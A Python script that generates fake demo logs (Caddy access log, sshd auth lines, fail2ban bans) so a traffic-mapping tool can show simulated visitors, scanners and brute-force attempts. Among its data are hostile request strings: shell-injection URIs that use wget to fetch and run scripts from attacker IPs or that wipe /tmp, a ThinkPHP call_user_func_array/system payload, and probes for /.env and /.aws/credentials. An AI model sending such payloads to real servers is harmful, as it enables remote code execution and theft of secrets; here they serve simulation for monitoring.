"""Generated traffic for `./trafficmap.sh demo`: the last hours of a small
site's Caddy access log, sshd lines of auth.log and fail2ban bans.

    python3 tools/demo_traffic.py OUTDIR [HOURS]

Writes OUTDIR/access.log, OUTDIR/auth.log and OUTDIR/fail2ban.log. The
addresses are real public ranges, so GeoIP places them; none of the
requests happened."""

import json
import os
import random
import sys
import time

# Visitors and attackers by network prefix, with weights. GeoIP decides the
# country.
VISITORS = {"77.88.8.": 40, "80.156.": 25, "81.2.69.": 20, "8.8.4.": 15, "90.84.": 12, "145.100.": 10,
            "133.242.": 6, "200.160.": 5, "49.44.": 5, "95.165.": 30}
ATTACKERS = {"116.62.": 20, "113.160.": 12, "45.148.10.": 15, "185.220.101.": 12, "211.234.": 6,
             "103.152.": 8, "193.32.162.": 10, "179.43.": 4}
PAGES = ["/", "/", "/", "/blog/", "/blog/how-to-backup", "/blog/docker-tips", "/about", "/contact",
         "/static/app.js", "/static/style.css", "/api/items/%d", "/api/search?q=x", "/img/logo.png"]
BROWSERS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Version/18.1 Safari/605.1.15"]
BOTS = ["Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (compatible; YandexBot/3.0)", "Mozilla/5.0 (compatible; bingbot/2.0)",
        "python-requests/2.32", "curl/8.5.0"]
SCANNERS = ["Mozilla/5.0 zgrab/0.x", "Go-http-client/1.1", "Mozilla/5.0 (Windows NT 6.1)", "python-requests/2.28"]
PROBES = ["/wp-login.php", "/xmlrpc.php", "/.env", "/.git/config", "/phpmyadmin/", "/admin", "/cgi-bin/luci",
          "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/.aws/credentials", "/backup.sql",
          "/actuator/env", "/boaform/admin/formLogin", "/config.json", "/server-status"]
COMMANDS = ["/shell?cd+/tmp;wget+http://45.148.10.9/x.sh;sh+x.sh",
            "/cgi-bin/;rm+-rf+/tmp/*;wget+http://193.32.162.5/mips",
            "/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"]
USERS = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "git", "user", "deploy"]


def address(rng, prefix):
    parts = prefix.rstrip(".").split(".")
    while len(parts) < 4:
        parts.append(str(rng.randint(1, 254)))
    return ".".join(parts)


def pick(rng, weights):
    return rng.choices(list(weights), weights=list(weights.values()))[0]


def web_line(rng, t, ip, method, uri, status, ua, ctype="text/html; charset=utf-8", duration=None, size=None):
    return json.dumps({
        "level": "info", "ts": t, "logger": "http.log.access.log0", "msg": "handled request",
        "request": {"remote_ip": ip, "remote_port": str(rng.randint(1024, 65000)), "client_ip": ip,
                    "proto": "HTTP/2.0", "method": method, "host": "example.com", "uri": uri,
                    "headers": {"User-Agent": [ua], "Accept": ["*/*"]}},
        "bytes_read": 0, "user_id": "",
        "duration": duration if duration is not None else max(0.0004, rng.lognormvariate(-3.6, 0.8)),
        "size": size or rng.randint(300, 40000), "status": status,
        "resp_headers": {"Content-Type": [ctype], "Server": ["Caddy"]}}, separators=(",", ":"))


def web(rng, start, now):
    lines, t = [], start
    while t < now:
        hour = (t - start) / 3600
        t += rng.expovariate(0.06 + 0.04 * (hour > (now - start) / 7200))  # busier later
        r = rng.random()
        if r < 0.62:
            page = rng.choice(PAGES).replace("%d", str(rng.randint(1, 500)))
            # A slow, failing API for half an hour, an hour before now.
            slow = now - 5400 < t < now - 3600 and page.startswith("/api")
            status = 200 if rng.random() > 0.02 else rng.choice([404, 500, 502])
            lines.append((t, web_line(rng, t, address(rng, pick(rng, VISITORS)), "GET", page, status,
                                      rng.choice(BROWSERS), duration=rng.uniform(0.8, 2.5) if slow else None)))
            if slow and rng.random() < 0.5:
                lines.append((t + 0.1, web_line(rng, t + 0.1, address(rng, pick(rng, VISITORS)), "GET", page, 502,
                                                rng.choice(BROWSERS))))
        elif r < 0.78:
            lines.append((t, web_line(rng, t, address(rng, pick(rng, VISITORS)), "GET", rng.choice(PAGES).replace("%d", "1"),
                                      200, rng.choice(BOTS))))
        elif r < 0.95:
            lines.append((t, web_line(rng, t, address(rng, pick(rng, ATTACKERS)), rng.choice(["GET", "POST"]),
                                      rng.choice(PROBES), rng.choice([404, 404, 403, 301]), rng.choice(SCANNERS))))
        elif r < 0.98:
            lines.append((t, web_line(rng, t, address(rng, pick(rng, ATTACKERS)), "GET", rng.choice(COMMANDS), 404,
                                      "Mozilla/5.0")))
        else:
            lines.append((t, web_line(rng, t, address(rng, pick(rng, ATTACKERS)), "CONNECT", "example.org:443", 405,
                                      "Go-http-client/1.1")))
    # One real leak, 40 minutes ago: .env served as a file.
    t = now - 2400
    lines.append((t, web_line(rng, t, "185.220.101.44", "GET", "/.env", 200, SCANNERS[0],
                              ctype="application/octet-stream", size=412)))
    return sorted(lines)


def ssh(rng, start, now):
    def iso(t):
        return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t)) + ".%06d+00:00" % rng.randint(0, 999999)

    auth, bans, banned = [], [], set()
    for _ in range(int(150 * (now - start) / 3600)):
        t, ip, user = rng.uniform(start, now), address(rng, pick(rng, ATTACKERS)), rng.choice(USERS)
        port, k = rng.randint(1024, 65000), rng.random()
        if k < 0.55:
            msg = f"Failed password for {'root' if user == 'root' else 'invalid user ' + user} from {ip} port {port} ssh2"
        elif k < 0.75:
            msg = f"Invalid user {user} from {ip} port {port}"
        elif k < 0.93:
            msg = f"Connection closed by {ip} port {port} [preauth]"
        else:
            msg = f"banner exchange: Connection from {ip} port {port}: invalid format"
        auth.append((t, f"{iso(t)} demo sshd[{rng.randint(1000, 99999)}]: {msg}"))
        if k < 0.75 and ip not in banned and rng.random() < 0.12:
            banned.add(ip)
            bans.append((t + 5, time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(t + 5))
                         + ",%03d fail2ban.actions        [812]: NOTICE  [sshd] Ban %s" % (rng.randint(0, 999), ip)))
    # Your own logins: one at the start, one 25 minutes ago.
    for t in (start + 1800, now - 1500):
        auth.append((t, f"{iso(t)} demo sshd[4242]: Accepted publickey for deploy from 95.165.28.10 port 51234 ssh2: ED25519 SHA256:demo"))
    return sorted(auth), sorted(bans)


def main():
    out = sys.argv[1]
    hours = float(sys.argv[2]) if len(sys.argv) > 2 else 6
    rng = random.Random(7)
    now = time.time()
    start = now - hours * 3600
    os.makedirs(out, exist_ok=True)
    auth, bans = ssh(rng, start, now)
    for name, lines in (("access.log", web(rng, start, now)), ("auth.log", auth), ("fail2ban.log", bans)):
        path = os.path.join(out, name)
        with open(path, "w") as f:
            f.writelines(line + "\n" for _, line in lines)
        os.chmod(path, 0o644)
    print(f"demo: {hours:g} hours of traffic in {out}")


if __name__ == "__main__":
    main()
